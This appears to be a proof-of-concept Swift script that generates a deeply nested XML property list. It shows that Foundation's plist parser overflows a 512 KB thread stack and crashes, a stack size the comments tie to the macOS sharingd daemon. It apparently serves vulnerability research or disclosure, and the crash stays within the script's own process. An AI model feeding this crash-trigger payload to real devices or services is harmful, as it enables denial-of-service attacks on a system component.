// foundation_crash_limited_stack.swift
// Demonstrates Foundation XMLPlistScanner stack overflow on a 512KB-stack thread.
// This matches sharingd's cooperative thread configuration.
//
// Usage: swift foundation_crash_limited_stack.swift [depth]

import Foundation

func generateNestedPlist(depth: Int) -> Data {
    var parts = [String]()
    parts.append("<?xml version=\"1.0\" encoding=\"UTF-8\"?>")
    parts.append("<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">")
    parts.append("<plist version=\"1.0\">")
    for i in 0..<depth {
        parts.append("<dict><key>k\(i)</key>")
    }
    parts.append("<string>trigger</string>")
    for _ in 0..<depth {
        parts.append("</dict>")
    }
    parts.append("</plist>")
    return parts.joined(separator: "\n").data(using: .utf8)!
}

let depth = CommandLine.arguments.count > 1
    ? Int(CommandLine.arguments[1]) ?? 200
    : 200

print("Foundation XMLPlistScanner Stack Overflow Test (Limited Stack)")
print("==============================================================")
print("Depth: \(depth) nested <dict> elements")
print("macOS: \(ProcessInfo.processInfo.operatingSystemVersionString)")
print()

// Test 1: Main thread (8MB stack — should NOT crash)
print("--- Test 1: Main thread (8MB stack) ---")
let mainData = generateNestedPlist(depth: depth)
do {
    let obj = try PropertyListSerialization.propertyList(from: mainData, options: [], format: nil)
    print("  OK (parsed as \(type(of: obj)))")
} catch {
    print("  Parse error (no crash): \(error)")
}
print()

// Test 2: Thread with 512KB stack (matching sharingd cooperative thread)
print("--- Test 2: Custom thread with 512KB stack ---")
print("  Creating thread with stackSize=524288 (matching sharingd)...")
print("  If depth >= ~200, expect SIGBUS crash below...")
fflush(stdout)

let semaphore = DispatchSemaphore(value: 0)

let thread = Thread {
    let data = generateNestedPlist(depth: depth)
    do {
        let obj = try PropertyListSerialization.propertyList(from: data, options: [], format: nil)
        print("  OK (parsed as \(type(of: obj)))")
    } catch {
        print("  Parse error (no crash): \(error)")
    }
    semaphore.signal()
}
thread.stackSize = 512 * 1024  // 512 KB — same as sharingd cooperative thread
thread.qualityOfService = .default
thread.start()

// Wait for thread to finish (or crash)
let result = semaphore.wait(timeout: .now() + 10)
if result == .timedOut {
    print("  [!!!] Thread timed out — likely crashed")
} else {
    print()
    print("No crash at depth \(depth).")
}
